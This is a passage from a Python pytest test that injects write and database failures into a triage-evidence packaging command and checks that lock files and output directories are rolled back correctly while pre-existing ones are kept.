                {
                    "plan": tid_1,
                    "artifacts_dir": "clean_arts",
                    "output_dir": "triage_evidence/fv3_02_db_rb",
                    "emit_decision_fragment": "decisions.d",
                },
            )
    assert not (frags_dir_1 / ".vpp.lock").exists()
    assert not frags_dir_1.exists()
    assert not (ws_dir / "triage_evidence" / "fv3_02_db_rb").exists()

    # 2b. FV3-02 (Target 2 failure after Target 1 succeeds in newly created non-existent decisions.d/):
    real_write_frag = gth_mod.write_decision_fragment
    real_build_entries = gth_mod._build_decision_entries_from_clean_bundle
    call_count = {"n": 0}

    def _two_entries(*a: Any, **kw: Any) -> Any:
        base = real_build_entries(*a, **kw)
        second = json.loads(json.dumps(base[0]))
        second["id"] = base[0]["id"] + "_second"
        return [base[0], second]

    def _fail_on_second_write(*a: Any, **kw: Any) -> Any:
        call_count["n"] += 1
        if call_count["n"] == 1:
            return real_write_frag(*a, **kw)
        raise OSError("injected target-2 write failure")

    with monkeypatch.context() as mp:
        mp.setattr(gth_mod, "_build_decision_entries_from_clean_bundle", _two_entries)
        mp.setattr(gth_mod, "write_decision_fragment", _fail_on_second_write)
        with pytest.raises(OSError, match="injected target-2 write failure"):
            app_dec1.dispatch(
                "gui_pack_triage_evidence",
                {
                    "plan": tid_1,
                    "artifacts_dir": "clean_arts",
                    "output_dir": "triage_evidence/fv3_02_tgt2_rb",
                    "emit_decision_fragment": "decisions.d",
                },
            )
    assert call_count["n"] == 2
    assert not (frags_dir_1 / ".vpp.lock").exists()
    assert not frags_dir_1.exists()
    assert not (ws_dir / "triage_evidence" / "fv3_02_tgt2_rb").exists()

    # 2c. Pre-existing decisions.d/ and pre-existing .vpp.lock MUST NOT be deleted on rollback
    frags_dir_1.mkdir(parents=True)
    pre_lock = frags_dir_1 / ".vpp.lock"
    pre_lock.write_bytes(b"")
    pre_lock_ino = os.lstat(str(pre_lock)).st_ino
    with monkeypatch.context() as mp:
        mp.setattr(
            gth_mod,
            "_append_rechained_ledger_events_to_db",
            lambda *_a, **_kw: (_ for _ in ()).throw(RuntimeError("injected DB failure with pre-existing lock")),
        )
        with pytest.raises(RuntimeError, match="pre-existing lock"):
            app_dec1.dispatch(
                "gui_pack_triage_evidence",
                {
                    "plan": tid_1,
                    "artifacts_dir": "clean_arts",
                    "output_dir": "triage_evidence/fv3_02_prelock",
                    "emit_decision_fragment": "decisions.d",
                },
            )
    assert frags_dir_1.exists()
    assert pre_lock.exists() and os.lstat(str(pre_lock)).st_ino == pre_lock_ino
    assert list(frags_dir_1.glob("*.yaml")) == []
